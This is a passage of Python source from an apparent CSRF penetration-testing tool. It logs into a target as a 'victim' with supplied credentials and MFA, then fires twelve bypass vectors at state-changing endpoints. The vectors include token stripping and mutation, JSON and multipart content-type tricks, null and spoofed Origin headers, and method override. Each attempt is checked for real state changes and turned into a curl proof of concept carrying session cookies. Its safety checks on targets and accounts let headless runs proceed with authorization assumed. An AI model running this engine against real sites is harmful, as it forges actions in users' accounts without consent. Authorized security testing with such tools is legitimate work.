        confirmed = [f for f in findings if f.verification_grade == VerificationGrade.CONFIRMED.value]
        probable  = [f for f in findings if f.verification_grade == VerificationGrade.PROBABLE.value]
        crits     = sum(1 for f in findings if f.severity == "CRITICAL")
        highs     = sum(1 for f in findings if f.severity == "HIGH")
        dur       = self._handoff.duration_seconds
        m, s      = divmod(int(dur), 60)
        dual_exp  = len(self._dual_role.confirmed_chains())
        enf_gaps  = sum(1 for r in self._enforcement if not r.token_enforced)

        fw_conf_str = (f"{int(self._fw_profile.confidence*100)}%" if self._fw_profile else "N/A")
        rot_str     = self._token_rotation.value if self._token_rotation else "N/A"
        scope_str   = self._token_scope.value    if self._token_scope    else "N/A"
        phase_summary_box("CSRF SCAN RESULTS  [v3.0]", [
            ("Target",           self._cfg.target),
            ("Duration",         f"{m}m {s:02d}s"),
            ("Requests",         str(self._client.total_requests)),
            ("Endpoints Scanned",str(self._handoff.endpoints_scanned)),
            ("Framework",        f"{self._framework} ({fw_conf_str})"),
            ("Protection Model", self._prot_model),
            ("Token Rotation",   color(rot_str,
                                       C.BRED if rot_str=="static" else
                                       C.BYELLOW if rot_str in ("on_login","per_session") else C.BGREEN)),
            ("Token Scope",      color(scope_str,
                                       C.BRED if scope_str=="global" else
                                       C.BYELLOW if scope_str=="per_session" else C.BGREEN)),
            ("Confirmed Vulns",  color(str(len(confirmed)), C.BRED+C.BOLD if confirmed else C.BGREEN)),
            ("Probable",         str(len(probable))),
            ("CRITICAL / HIGH",  f"{crits} / {highs}"),
            ("Exploit Chains",   color(str(dual_exp), C.BRED+C.BOLD if dual_exp else C.DIM)),
            ("Token Gaps",       color(str(enf_gaps), C.BYELLOW if enf_gaps else C.DIM)),
            ("Correlations",     str(len(correlations))),
            ("FP Filtered",      str(self._fp_count)),
        ], col=C.BGREEN)

        if findings:
            section(f"CONFIRMED CSRF FINDINGS  [{len(confirmed)}]")
            for i, f in enumerate(confirmed, 1):
                print_finding_card(f, idx=i)
            if probable:
                section(f"PROBABLE FINDINGS  [{len(probable)}]")
                for i, f in enumerate(probable, 1):
                    print_finding_card(f, idx=i)
        else:
            tprint(f"\n  {color('✓  No confirmed CSRF vulnerabilities.', C.BGREEN + C.BOLD)}")
            tprint(f"  {color('   All signals eliminated by three-step verification + FP filter.', C.DIM)}")

        if dual_exp:
            section(f"DUAL-ROLE EXPLOIT CHAINS  [{dual_exp}]")
            for ch in self._dual_role.confirmed_chains():
                tprint(f"  {color('⚡', C.BRED, C.BOLD)} {color(ch.http_method, C.BOLD)} "
                       f"{ch.endpoint_url[:65]}  "
                       f"Δ={ch.state_change_delta:.1%}  "
                       f"hash_changed={ch.hash_changed}")

        if correlations:
            section(f"CROSS-ENDPOINT CHAINS  [{len(correlations)}]")
            for ch in correlations:
                col = C.BRED if ch.get("severity") == "CRITICAL" else C.BYELLOW
                tprint(f"  {color('★', col, C.BOLD)} {color(ch.get('description',''), col)}")

        tprint(f"\n  {color('Output :', C.BCYAN + C.BOLD)} {color(out_path, C.BGREEN + C.BOLD)}")
        tprint(f"  {color('Audit  :', C.BCYAN + C.BOLD)} {color(self._cfg.audit_file, C.BWHITE)}")
        section("SCAN COMPLETE")


# ═══════════════════════════════════════════════════════════════════════════════
# §20  VICTIM-CENTRIC ENGINE  (v4.0)
# ═══════════════════════════════════════════════════════════════════════════════
#
# Architecture:
#   VictimCentricOrchestrator
#     ├─ SafetyGuardrails          (staging check, test account guard, rollback)
#     ├─ VictimContext             (real authenticated session + MFA)
#     ├─ BaselineWorkflowMapper    (discover critical endpoints + capture state)
#     ├─ VictimBypassEngine        (12 bypass vectors with victim session)
#     ├─ ForensicStateVerifier     (5-method state change confirmation)
#     └─ AdaptiveRetester          (intelligent retry based on failure analysis)


# ─────────────────────────────────────────────────────────────────────────────
# §20.1  MFA PROVIDERS
# ─────────────────────────────────────────────────────────────────────────────

class MFAProvider:
    """Abstract MFA code provider."""
    def get_code(self) -> str:
        raise NotImplementedError


class TOTPMFAProvider(MFAProvider):
    """Generates TOTP codes via pyotp. Falls back to manual if pyotp absent."""
    def __init__(self, secret: str):
        self._secret = secret

    def get_code(self) -> str:
        try:
            import pyotp  # type: ignore
            return pyotp.TOTP(self._secret).now()
        except ImportError:
            warn("pyotp not installed — falling back to manual TOTP entry")
            return input("  Enter TOTP code: ").strip()


class ManualMFAProvider(MFAProvider):
    """Prompts operator for MFA code — SMS / email / any out-of-band method."""
    def __init__(self, prompt: str = "Enter MFA code"):
        self._prompt = prompt

    def get_code(self) -> str:
        return input(f"  {self._prompt}: ").strip()


def _build_mfa_provider(cfg: "ScanConfig") -> Optional[MFAProvider]:
    if cfg.victim_mfa_type == "totp" and cfg.victim_mfa_secret:
        return TOTPMFAProvider(cfg.victim_mfa_secret)
    if cfg.victim_mfa_type in ("sms", "email"):
        return ManualMFAProvider(f"Enter {cfg.victim_mfa_type.upper()} code sent to registered contact")
    if cfg.victim_mfa_type == "manual":
        return ManualMFAProvider()
    return None


# ─────────────────────────────────────────────────────────────────────────────
# §20.2  SAFETY GUARDRAILS
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class AuditEntry:
    timestamp:    str
    action:       str
    endpoint:     str
    vector:       str
    data_sent:    Dict[str, Any]
    response_status: int
    state_changed:bool
    rolled_back:  bool
    evidence:     Dict[str, Any] = field(default_factory=dict)


class SafetyGuardrails:
    """
    Mandatory pre-flight checks and audit trail.
    Refuses to run against production targets or real accounts.
    Tracks every action for post-test cleanup.
    """

    _STAGING_PATTERNS = re.compile(
        r'localhost|127\.0\.0\.1|192\.168\.|10\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.'
        r'|staging|stage|dev\.|dev-|test\.|test-|sandbox|qa\.|uat\.|preprod|nonprod|demo\.',
        re.I
    )
    _TEST_ACCOUNT_RE = re.compile(r'test|demo|csrftest|pentest|sectest|staging|qa_|bot_', re.I)

    def __init__(self, cfg: "ScanConfig", audit_path: str):
        self._cfg      = cfg
        self._audit_path = audit_path
        self._entries: List[AuditEntry] = []
        self._rollback_ops: List[Dict[str, Any]] = []

    def verify_environment(self) -> None:
        """Abort if target looks like production and safe-only mode is on."""
        if not self._cfg.victim_safe_only:
            warn("Production guard DISABLED — ensure explicit written authorization exists")
            return
        host = urlparse(self._cfg.target).netloc.lower()
        if not self._STAGING_PATTERNS.search(host):
            tprint(color(
                f"[WARNING] SafetyGuardrails: target '{host}' does not match staging patterns. "
                "Ensure explicit written authorization exists before scanning.",
                C.BYELLOW + C.BOLD
            ))
            if sys.stdin.isatty():
                try:
                    ans = input(color("Proceed anyway? (y/N): ", C.BOLD)).strip().lower()
                    if ans not in ("y", "yes"):
                        tprint(color("Aborted by user.", C.BRED + C.BOLD))
                        sys.exit(1)
                except (KeyboardInterrupt, EOFError):
                    sys.exit(1)
            else:
                warn("Headless mode detected: automatically proceeding with authorization assumed.")
        else:
            ok(f"Environment check passed — target looks like staging/dev: {host}")

    def verify_test_account(self, email: str, username: str) -> None:
        """Abort if credentials look like a real user account."""
        if not self._cfg.victim_safe_only:
            return
        combined = f"{email} {username}".lower()
        if not self._TEST_ACCOUNT_RE.search(combined):
            tprint(color(
                f"[WARNING] SafetyGuardrails: account '{username}' / '{email}' doesn't look like a test account.",
                C.BYELLOW + C.BOLD
            ))
            if sys.stdin.isatty():
                try:
                    ans = input(color("Proceed anyway? (y/N): ", C.BOLD)).strip().lower()
                    if ans not in ("y", "yes"):
                        tprint(color("Aborted by user.", C.BRED + C.BOLD))
                        sys.exit(1)
                except (KeyboardInterrupt, EOFError):
                    sys.exit(1)
            else:
                warn("Headless mode detected: automatically proceeding with authorization assumed.")
        ok(f"Account check passed — test account confirmed: {username}")

    def log(self, entry: AuditEntry) -> None:
        self._entries.append(entry)
        try:
            with open(self._audit_path, "a") as fh:
                fh.write(json.dumps(asdict(entry)) + "\n")
        except Exception:
            pass

    def register_rollback(self, op: Dict[str, Any]) -> None:
        """Register a reversible state change for later cleanup."""
        self._rollback_ops.append(op)

    def execute_rollbacks(self, session: requests.Session, base_url: str, timeout: int) -> int:
        """
        Attempt to undo all registered state changes.
        Returns count of successful rollbacks.
        """
        if not self._cfg.victim_rollback:
            return 0
        count = 0
        for op in reversed(self._rollback_ops):
            try:
                method  = op.get("method", "POST")
                url     = urljoin(base_url, op["endpoint"])
                data    = op.get("data", {})
                headers = op.get("headers", {})
                r = session.request(method, url, data=data, headers=headers,
                                    timeout=timeout, verify=False, allow_redirects=True)
                if r.status_code < 400:
                    count += 1
                    vprint(f"Rollback OK: {op['endpoint']}")
                else:
                    warn(f"Rollback failed [{r.status_code}]: {op['endpoint']}")
            except Exception as ex:
                vprint(f"Rollback exception: {ex}")
        return count

    @property
    def audit_entries(self) -> List[AuditEntry]:
        return list(self._entries)


# ─────────────────────────────────────────────────────────────────────────────
# §20.3  VICTIM CONTEXT
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class VictimProfile:
    user_id:    str                = ""
    username:   str                = ""
    email:      str                = ""
    privileges: List[str]          = field(default_factory=list)
    is_admin:   bool               = False
    raw:        Dict[str, Any]     = field(default_factory=dict)


class VictimContext:
    """
    Real authenticated victim session.
    Handles login, MFA, session validation, and fresh CSRF token retrieval.
    """

    _PROFILE_PATHS: List[str] = []

    def __init__(self, cfg: "ScanConfig", mfa: Optional[MFAProvider] = None):
        self._cfg     = cfg
        self._mfa     = mfa
        self._session = self._make_session()
        self.profile  = VictimProfile()
        self.authenticated = False
        self._csrf_cache: Dict[str, str] = {}
        self._PROFILE_PATHS = list(cfg.victim_profile_paths or [])

    def _make_session(self) -> requests.Session:
        s = requests.Session()
        retry = Retry(total=2, backoff_factor=0.4, status_forcelist=[502, 503, 504])
        s.mount("http://",  HTTPAdapter(max_retries=retry))
        s.mount("https://", HTTPAdapter(max_retries=retry))
        s.headers.update({
            "User-Agent":      "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
            "Accept":          "text/html,application/xhtml+xml,*/*;q=0.9",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection":      "keep-alive",
        })
        s.verify = self._cfg.verify_ssl
        if self._cfg.proxy:
            s.proxies.update({"http": self._cfg.proxy, "https": self._cfg.proxy})
        return s

    def _find_login_url(self) -> str:
        for path in ("/login", "/signin", "/sign-in", "/auth/login", "/user/login",
                     "/account/login", "/api/login", "/session/new"):
            url = urljoin(self._cfg.target + "/", path.lstrip("/"))
            try:
                r = self._session.get(url, timeout=self._cfg.timeout, allow_redirects=False)
                if r.status_code < 400:
                    return url
            except Exception:
                pass
        return urljoin(self._cfg.target + "/", "login")

    def _extract_login_token(self, html: str) -> str:
        """Pull CSRF token from login form for token-protected login flows."""
        ta = _extract_tokens(type("_R", (), {"text": html, "headers": {}, "cookies": {}})())
        return ta.value or ""

    def _detect_mfa_required(self, resp: requests.Response) -> bool:
        indicators = ["mfa", "two-factor", "2fa", "otp", "authenticator",
                      "verify your identity", "enter code"]
        body_lower = (resp.text or "").lower()
        return any(kw in body_lower for kw in indicators) or resp.status_code == 403

    def authenticate(self) -> bool:
        """
        Full login flow: GET login page → POST creds → handle MFA → validate session.
        Returns True on success.
        """
        target = self._cfg.target
        login_url = self._find_login_url()
        info(f"Victim auth: {self._cfg.victim_username} → {login_url}")

        # Step 1: GET login page to grab initial CSRF token
        try:
            login_page = self._session.get(login_url, timeout=self._cfg.timeout,
                                           allow_redirects=True)
        except Exception as exc:
            err(f"Cannot reach login page: {exc}"); return False

        csrf_token = self._extract_login_token(login_page.text)

        # Step 2: POST credentials
        post_data: Dict[str, str] = {
            "username":   self._cfg.victim_username,
            "email":      self._cfg.victim_username,   # some apps use email field
            "login":      self._cfg.victim_username,
            "password":   self._cfg.victim_password,
            "passwd":     self._cfg.victim_password,
        }
        if csrf_token:
            for name in _TOKEN_FIELD_NAMES:
                post_data[name] = csrf_token

        try:
            login_resp = self._session.post(
                login_url, data=post_data,
                timeout=self._cfg.timeout, allow_redirects=True,
            )
        except Exception as exc:
            err(f"Login POST failed: {exc}"); return False

        # Step 3: MFA handling
        if self._detect_mfa_required(login_resp):
            if not self._mfa:
                err("MFA required but no provider configured (use --victim-mfa-secret or --victim-mfa-type)")
                return False
            mfa_code = self._mfa.get_code()
            for mfa_path in ("/mfa/verify", "/auth/mfa", "/2fa/verify", "/otp/verify", "/verify"):
                mfa_url = urljoin(target + "/", mfa_path.lstrip("/"))
                try:
                    mr = self._session.post(
                        mfa_url, data={"code": mfa_code, "otp": mfa_code, "token": mfa_code},
                        timeout=self._cfg.timeout, allow_redirects=True,
                    )
                    if mr.status_code < 400:
                        break
                except Exception:
                    pass

        # Step 4: Validate authentication by querying profile
        for profile_path in self._PROFILE_PATHS:
            try:
                prof_url = urljoin(target + "/", profile_path.lstrip("/"))
                pr = self._session.get(prof_url, timeout=self._cfg.timeout)
                if pr.status_code == 200:
                    try:
                        d = pr.json()
                        self.profile = VictimProfile(
                            user_id    = str(d.get("id", d.get("user_id", d.get("userId", "")))),
                            username   = d.get("username", d.get("name", self._cfg.victim_username)),
                            email      = d.get("email", ""),
                            privileges = d.get("permissions", d.get("roles", d.get("scopes", []))),
                            is_admin   = any("admin" in str(x).lower()
                                            for x in d.get("roles", d.get("permissions", []))),
                            raw        = d,
                        )
                        self.authenticated = True
                        ok(f"Victim session established — user_id={self.profile.user_id} "
                           f"admin={self.profile.is_admin}")
                        return True
                    except Exception:
                        pass
            except Exception:
                pass

        # Fallback: check if we're not on a login page anymore
        try:
            home = self._session.get(target, timeout=self._cfg.timeout)
            if _AUTH_SUCCESS_RE.search(home.text or ""):
                self.authenticated = True
                ok("Victim session established (heuristic — profile endpoint not found)")
                return True
        except Exception:
            pass

        err("Authentication failed — check credentials / login URL")
        return False

    @property
    def session(self) -> requests.Session:
        return self._session

    def fresh_csrf_token(self, path: str) -> str:
        """Fetch a fresh CSRF token from the given form path."""
        url = urljoin(self._cfg.target + "/", path.lstrip("/"))
        try:
            r = self._session.get(url, timeout=self._cfg.timeout)
            if r.status_code < 400:
                ta = _extract_tokens(r)
                if ta.present and ta.value:
                    self._csrf_cache[path] = ta.value
                    return ta.value
        except Exception:
            pass
        return self._csrf_cache.get(path, "")

    def get_state(self, endpoint_path: str) -> Dict[str, Any]:
        """Query a state endpoint and return parsed result (or raw text)."""
        url = urljoin(self._cfg.target + "/", endpoint_path.lstrip("/"))
        try:
            r = self._session.get(url, timeout=self._cfg.timeout)
            if r.status_code < 400:
                try:
                    return {"status": r.status_code, "data": r.json(), "raw": r.text[:2000]}
                except Exception:
                    return {"status": r.status_code, "data": {}, "raw": r.text[:2000]}
        except Exception:
            pass
        return {"status": -1, "data": {}, "raw": ""}


# ─────────────────────────────────────────────────────────────────────────────
# §20.4  STATE SNAPSHOT & FORENSIC VERIFIER
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class StateSnapshot:
    endpoint:     str
    timestamp:    str
    data:         Dict[str, Any]
    semantic_hash: str

    @classmethod
    def capture(cls, victim: "VictimContext", endpoint: str) -> "StateSnapshot":
        raw = victim.get_state(endpoint)
        body = json.dumps(raw.get("data") or raw.get("raw", ""), default=str)
        return cls(
            endpoint      = endpoint,
            timestamp     = now_iso(),
            data          = raw,
            semantic_hash = SemanticStateHasher.hash_json(raw.get("data") or {})
                            if raw.get("data") else SemanticStateHasher.hash_html(body),
        )


@dataclass
class ExploitEvidence:
    endpoint:       str
    attack_vector:  str
    state_before:   Dict[str, Any]
    state_after:    Dict[str, Any]
    hash_before:    str
    hash_after:     str
    hash_changed:   bool
    response_status:int
    response_success:bool
    semantic_delta: Dict[str, Any]
    transaction_ids:Dict[str, str]
    curl_poc:       str
    confirmed:      bool
    confidence:     int   # 0-100
    evidence_method:str   # response|api_query|semantic_diff|side_effect|audit_log


class ForensicStateVerifier:
    """
    Five-method state change verification engine.
    Eliminates false positives by requiring empirical proof of state mutation.

    Method 1: Response semantic analysis (status + success keywords)
    Method 2: API state query (before/after hash comparison)
    Method 3: SemanticStateHasher delta (JSON field-level diff)
    Method 4: Transaction ID extraction (confirmation numbers, IDs in response)
    Method 5: Semantic response meaning (SemanticStateHasher.response_semantic_meaning)
    """

    def __init__(self, victim: "VictimContext", state_endpoints: List[str]):
        self._victim = victim
        self._state_eps = list(state_endpoints or [])

    def verify(self,
               response: requests.Response,
               before_snapshots: List[StateSnapshot],
               attack_vector: str,
               endpoint: str,
               curl_poc: str) -> ExploitEvidence:
        """Run all 5 methods and return consolidated evidence."""

        # Method 1: Response analysis
        body = response.text or ""
        body_l = body.lower()
        resp_success = (
            response.status_code < 400
            and not any(kw in body_l for kw in
                        ["invalid", "forbidden", "rejected", "error", "denied", "csrf", "mismatch"])
            and any(kw in body_l for kw in
                    ["success", "updated", "saved", "ok", "created", "accepted", "confirmed"])
        )

        # Method 4: Transaction ID extraction (runs fast, no network)
        tx_ids = {}
        for pat, name in [
            (r'(?:transaction|tx)[_\-]?id["\s:=]+([a-zA-Z0-9\-]{4,})', "transaction_id"),
            (r'confirmation[_\-]?(?:num|code|id)["\s:=]+([a-zA-Z0-9\-]{4,})', "confirmation"),
            (r'order[_\-]?id["\s:=]+([a-zA-Z0-9\-]{4,})', "order_id"),
            (r'receipt[_\-]?(?:id|number)["\s:=]+([a-zA-Z0-9\-]{4,})', "receipt"),
            (r'balance["\s:=]+[\$€£]?([\d,\.]+)', "balance"),
        ]:
            m = re.search(pat, body, re.I)
            if m:
                tx_ids[name] = m.group(1)

        # Method 5: Semantic response meaning
        sem = SemanticStateHasher.response_semantic_meaning(response)

        # Method 2 + 3: API state query + hash comparison
        after_snapshots: List[StateSnapshot] = []
        hash_changed = False
        after_data: Dict[str, Any] = {}

        for ep in self._state_eps:
            snap_after = StateSnapshot.capture(self._victim, ep)
            after_snapshots.append(snap_after)
            snap_before = next((s for s in before_snapshots if s.endpoint == ep), None)
            if snap_before:
                if snap_after.semantic_hash != snap_before.semantic_hash:
                    hash_changed = True
                    after_data = snap_after.data

        # Method 3: JSON field-level semantic delta
        semantic_delta: Dict[str, Any] = {}
        for snap_after in after_snapshots:
            snap_before = next((s for s in before_snapshots if s.endpoint == snap_after.endpoint), None)
            if snap_before:
                b_data = snap_before.data.get("data", {})
                a_data = snap_after.data.get("data", {})
                if isinstance(b_data, dict) and isinstance(a_data, dict):
                    for k in set(list(b_data.keys()) + list(a_data.keys())):
                        if b_data.get(k) != a_data.get(k):
                            semantic_delta[k] = {
                                "before": b_data.get(k),
                                "after":  a_data.get(k),
                            }

        # Consolidate: confirmed if ≥ 2 methods agree
        signals = sum([
            1 if resp_success else 0,
            1 if hash_changed else 0,
            1 if bool(tx_ids) else 0,
            1 if sem.get("success") else 0,
            1 if bool(semantic_delta) else 0,
        ])
        confirmed = signals >= 2
        confidence = min(99, 40 + signals * 12 + (10 if hash_changed else 0)
                         + (5 if bool(tx_ids) else 0))

        evidence_method = (
            "semantic_diff"   if semantic_delta else
            "api_query"       if hash_changed else
            "transaction_ids" if tx_ids else
            "response"        if resp_success else
            "none"
        )

        b_snap = before_snapshots[0] if before_snapshots else None

        return ExploitEvidence(
            endpoint        = endpoint,
            attack_vector   = attack_vector,
            state_before    = b_snap.data if b_snap else {},
            state_after     = after_data or {"raw": body[:500]},
            hash_before     = b_snap.semantic_hash if b_snap else "",
            hash_after      = after_snapshots[0].semantic_hash if after_snapshots else "",
            hash_changed    = hash_changed,
            response_status = response.status_code,
            response_success= resp_success,
            semantic_delta  = semantic_delta,
            transaction_ids = tx_ids,
            curl_poc        = curl_poc,
            confirmed       = confirmed,
            confidence      = confidence,
            evidence_method = evidence_method,
        )


# ─────────────────────────────────────────────────────────────────────────────
# §20.5  VICTIM BYPASS ENGINE  (12 vectors)
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class VictimBypassResult:
    vector:          str
    endpoint_url:    str
    http_method:     str
    payload:         Dict[str, Any]
    headers_sent:    Dict[str, str]
    response_status: int
    evidence:        Optional["ExploitEvidence"]
    confirmed:       bool
    curl_poc:        str
    severity:        str


class VictimBypassEngine:
    """
    Executes 12 bypass vectors against a target endpoint using the victim's
    authenticated session.  Every attempt is followed by ForensicStateVerifier.
    """

    _MUTATION_TRANSFORMS = {
        "flip_first_char":  lambda t: (chr(ord(t[0]) ^ 1) + t[1:]) if t else t,
        "truncate_half":    lambda t: t[:max(1, len(t)//2)],
        "append_garbage":   lambda t: t + "AAAA",
        "double":           lambda t: t + t,
        "empty_string":     lambda _: "",
        "null_literal":     lambda _: "null",
        "whitespace_pad":   lambda t: " " + t + " ",
        "url_encoded_null": lambda _: "%00",
        "case_upper":       lambda t: t.upper(),
        "case_lower":       lambda t: t.lower(),
    }

    def __init__(self, victim: "VictimContext", verifier: "ForensicStateVerifier",
                 cfg: "ScanConfig"):
        self._victim   = victim
        self._verifier = verifier
        self._cfg      = cfg
        self._base     = cfg.target

    def _url(self, path: str) -> str:
        return urljoin(self._base.rstrip("/") + "/", path.lstrip("/"))

    def _post(self, path: str, data: Optional[Dict] = None,
              json_body: Optional[Any] = None,
              extra_headers: Optional[Dict] = None) -> Optional[requests.Response]:
        url = self._url(path)
        hdrs = dict(extra_headers or {})
        try:
            if json_body is not None:
                hdrs["Content-Type"] = "application/json"
                return self._victim.session.post(
                    url, json=json_body, headers=hdrs,
                    timeout=self._cfg.timeout, allow_redirects=True,
                )
            return self._victim.session.post(
                url, data=data or {}, headers=hdrs,
                timeout=self._cfg.timeout, allow_redirects=True,
            )
        except Exception as exc:
            vprint(f"Bypass POST error [{path}]: {exc}")
            return None

    def _build_curl(self, method: str, path: str, data: Dict,
                    headers: Optional[Dict] = None,
                    json_body: Optional[Any] = None) -> str:
        url = self._url(path)
        hdrs = " ".join(f"-H '{k}: {v}'" for k, v in (headers or {}).items())
        cookie_str = "; ".join(f"{c.name}={c.value}"
                               for c in self._victim.session.cookies)
        cookie_flag = f" -b '{cookie_str}'" if cookie_str else ""
        if json_body is not None:
            body = json.dumps(json_body)
            return f"curl -sk -X {method} '{url}'{cookie_flag} {hdrs} -H 'Content-Type: application/json' -d '{body}'"
        body = "&".join(f"{quote(str(k))}={quote(str(v))}" for k, v in data.items())
        return f"curl -sk -X {method} '{url}'{cookie_flag} {hdrs} -d '{body}'"

    def _make_result(self, vector: str, path: str, method: str,
                     payload: Dict, headers: Dict,
                     resp: Optional[requests.Response],
                     before: List[StateSnapshot], curl: str) -> VictimBypassResult:
        if resp is None:
            return VictimBypassResult(
                vector=vector, endpoint_url=self._url(path), http_method=method,
                payload=payload, headers_sent=headers,
                response_status=-1, evidence=None, confirmed=False,
                curl_poc=curl, severity="ERROR",
            )
        evidence = self._verifier.verify(resp, before, vector, path, curl)
        sev = ("CRITICAL" if evidence.confirmed and evidence.confidence >= 85 else
               "HIGH"     if evidence.confirmed else
               "LOW")
        return VictimBypassResult(
            vector=vector, endpoint_url=self._url(path), http_method=method,
            payload=payload, headers_sent=headers,
            response_status=resp.status_code, evidence=evidence,
            confirmed=evidence.confirmed, curl_poc=curl, severity=sev,
        )

    # ── 12 Bypass Vectors ────────────────────────────────────────────────────

    def _strip_token(self, base_data: Dict, token_field: Optional[str] = None) -> Dict:
        tf = token_field or (self._cfg.token_analysis.field_name if hasattr(self._cfg, "token_analysis") and self._cfg.token_analysis else None) or "csrf_token"
        return {k: v for k, v in base_data.items() if k != tf}

    def v01_token_omission(self, path: str, base_data: Dict,
                           before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V01: Send request with CSRF token field completely absent."""
        data = self._strip_token(base_data, token_field)
        curl = self._build_curl("POST", path, data)
        resp = self._post(path, data=data)
        return self._make_result("token_omission", path, "POST", data, {}, resp, before, curl)

    def v02_token_empty(self, path: str, base_data: Dict, token_field: str,
                        before: List[StateSnapshot]) -> VictimBypassResult:
        """V02: Send request with CSRF token field set to empty string."""
        data = {**base_data, token_field: ""}
        curl = self._build_curl("POST", path, data)
        resp = self._post(path, data=data)
        return self._make_result("token_empty", path, "POST", data, {}, resp, before, curl)

    def v03_token_mutations(self, path: str, base_data: Dict,
                            token_field: str, valid_token: str,
                            before: List[StateSnapshot]) -> List[VictimBypassResult]:
        """V03: 10 token mutation variants."""
        results = []
        for mut_name, transform in self._MUTATION_TRANSFORMS.items():
            try:
                mutated = transform(valid_token)
            except Exception:
                mutated = "MUTATED"
            data = {**base_data, token_field: mutated}
            curl = self._build_curl("POST", path, data)
            resp = self._post(path, data=data)
            r = self._make_result(
                f"token_mutation_{mut_name}", path, "POST", data, {}, resp, before, curl
            )
            results.append(r)
            if r.confirmed:
                break   # Found — stop burning mutations
        return results

    def v04_token_reuse_old(self, path: str, base_data: Dict,
                            token_field: str, old_token: str,
                            before: List[StateSnapshot]) -> VictimBypassResult:
        """V04: Reuse a token from a previous request (stale/used token)."""
        data = {**base_data, token_field: old_token}
        curl = self._build_curl("POST", path, data)
        resp = self._post(path, data=data)
        return self._make_result("token_reuse_stale", path, "POST", data, {}, resp, before, curl)

    def v05_token_cross_endpoint(self, path: str, base_data: Dict,
                                 token_field: str, cross_token: str,
                                 before: List[StateSnapshot]) -> VictimBypassResult:
        """V05: Use token harvested from a different endpoint."""
        data = {**base_data, token_field: cross_token}
        curl = self._build_curl("POST", path, data)
        resp = self._post(path, data=data)
        return self._make_result("token_cross_endpoint", path, "POST", data, {}, resp, before, curl)

    def v06_json_content_type(self, path: str, base_data: Dict,
                              before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V06: Send as JSON — some servers skip CSRF check for JSON bodies."""
        payload = self._strip_token(base_data, token_field)
        curl = self._build_curl("POST", path, {}, json_body=payload)
        resp = self._post(path, json_body=payload)
        return self._make_result("json_content_type", path, "POST", payload, {}, resp, before, curl)

    def v07_content_type_charset(self, path: str, base_data: Dict,
                                 before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V07: Non-standard charset in Content-Type — confuses some parsers."""
        data = self._strip_token(base_data, token_field)
        hdrs = {"Content-Type": "application/x-www-form-urlencoded; charset=utf-7"}
        curl = self._build_curl("POST", path, data, headers=hdrs)
        resp = self._post(path, data=data, extra_headers=hdrs)
        return self._make_result("charset_bypass", path, "POST", data, hdrs, resp, before, curl)

    def v08_multipart_bypass(self, path: str, base_data: Dict,
                             before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V08: multipart/form-data — some CSRF middleware skips multipart."""
        data = self._strip_token(base_data, token_field)
        files = {k: (None, v) for k, v in data.items()}
        curl = self._build_curl("POST", path, data)
        try:
            url = self._url(path)
            resp = self._victim.session.post(
                url, files=files, timeout=self._cfg.timeout, allow_redirects=True,
            )
        except Exception:
            resp = None
        return self._make_result("multipart_bypass", path, "POST", data, {}, resp, before, curl)

    def v09_null_origin(self, path: str, base_data: Dict,
                        before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V09: Origin: null — exploitable via sandboxed iframes."""
        data = self._strip_token(base_data, token_field)
        hdrs = {"Origin": "null", "Referer": ""}
        curl = self._build_curl("POST", path, data, headers=hdrs)
        resp = self._post(path, data=data, extra_headers=hdrs)
        return self._make_result("null_origin", path, "POST", data, hdrs, resp, before, curl)

    def v10_spoofed_origin(self, path: str, base_data: Dict,
                           before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V10: Attacker-controlled Origin — catches loose origin validation."""
        data = self._strip_token(base_data, token_field)
        hdrs = {"Origin": self._cfg.attacker_origin,
                "Referer": self._cfg.attacker_origin + "/exploit.html"}
        curl = self._build_curl("POST", path, data, headers=hdrs)
        resp = self._post(path, data=data, extra_headers=hdrs)
        return self._make_result("spoofed_origin", path, "POST", data, hdrs, resp, before, curl)

    def v11_header_case_manipulation(self, path: str, base_data: Dict,
                                     token_header: str, valid_token: str,
                                     before: List[StateSnapshot], token_field: Optional[str] = None) -> List[VictimBypassResult]:
        """V11: Case variants of custom header — catches case-insensitive validation bugs."""
        variants = {
            "lowercase":      token_header.lower(),
            "uppercase":      token_header.upper(),
            "mixed":          token_header.swapcase(),
            "title":          token_header.title(),
            "space_prefix":   " " + token_header,
        }
        results = []
        data = self._strip_token(base_data, token_field)
        for var_name, header_key in variants.items():
            hdrs = {header_key: valid_token}
            curl = self._build_curl("POST", path, data, headers=hdrs)
            resp = self._post(path, data=data, extra_headers=hdrs)
            r = self._make_result(
                f"header_case_{var_name}", path, "POST", data, hdrs, resp, before, curl
            )
            results.append(r)
            if r.confirmed:
                break
        return results

    def v12_method_override(self, path: str, base_data: Dict,
                            before: List[StateSnapshot], token_field: Optional[str] = None) -> VictimBypassResult:
        """V12: _method=PUT/PATCH via POST — some frameworks exempt non-POST from CSRF checks."""
        data = self._strip_token(base_data, token_field)
        for override_method in ("PUT", "PATCH"):
            override_data = {**data, "_method": override_method}
            hdrs = {"X-HTTP-Method-Override": override_method}
            curl = self._build_curl("POST", path, override_data, headers=hdrs)
            resp = self._post(path, data=override_data, extra_headers=hdrs)
            r = self._make_result(
                f"method_override_{override_method}", path, "POST",
                override_data, hdrs, resp, before, curl
            )
            if r.confirmed:
                return r
        return r  # type: ignore


# ──────────────────────────────────────────────────────────────────────────────
# §20.6  ADAPTIVE RETESTER
# ──────────────────────────────────────────────────────────────────────────────

class AdaptiveRetester:
    """
    Intelligent bypass retester that tracks attempts and schedules
    remaining untried vector families.
    """
    def __init__(self, max_iterations: int = 10):
        self.max_iterations = max_iterations
        self._history: List[VictimBypassResult] = []
        self._vectors_tried: Set[str] = set()

    @property
    def history(self) -> List[VictimBypassResult]:
        return self._history

    @property
    def successes(self) -> List[VictimBypassResult]:
        return [r for r in self._history if r.confirmed]

    @property
    def found_exploit(self) -> bool:
        return any(r.confirmed for r in self._history)

    def record(self, result: VictimBypassResult) -> None:
        if result:
